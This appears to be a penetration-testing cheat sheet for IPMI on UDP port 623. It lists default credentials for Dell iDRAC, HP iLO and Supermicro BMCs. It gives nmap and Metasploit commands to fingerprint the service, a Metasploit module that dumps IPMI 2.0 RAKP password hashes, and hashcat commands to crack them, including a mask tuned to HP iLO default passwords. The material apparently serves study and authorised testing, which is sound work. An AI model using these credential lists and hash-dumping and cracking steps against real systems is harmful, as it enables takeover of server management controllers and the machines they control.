# Port 623 (UDP) - IPMI

Intelligent Platform Management Interface (IPMI) is used by Baseboard Management Controllers (BMCs) such as Dell iDRAC, HP iLO, and Supermicro IPMI.

## Default Credentials

| Product | Username | Password |
| :--- | :--- | :--- |
| **Dell iDRAC** | `root` | `calvin` |
| **HP iLO** | `Administrator` | 8-char uppercase + digits |
| **Supermicro IPMI** | `ADMIN` | `ADMIN` |

## Footprinting

```bash
sudo nmap -sU --script ipmi-version -p 623 <TARGET_IP>
```

Metasploit:

```text
use auxiliary/scanner/ipmi/ipmi_version
set RHOSTS <TARGET_IP>
run
```

## Dumping & Cracking RAKP Hashes (IPMI 2.0)

```text
use auxiliary/scanner/ipmi/ipmi_dumphashes
set RHOSTS <TARGET_IP>
run
```

Crack with Hashcat (mode `7300`):

```bash
hashcat -m 7300 ~/hash2 /usr/share/wordlists/rockyou.txt
# HP iLO 8-char uppercase+digit mask:
hashcat -m 7300 ipmi.txt -a 3 ?1?1?1?1?1?1?1?1 -1 ?d?u
```
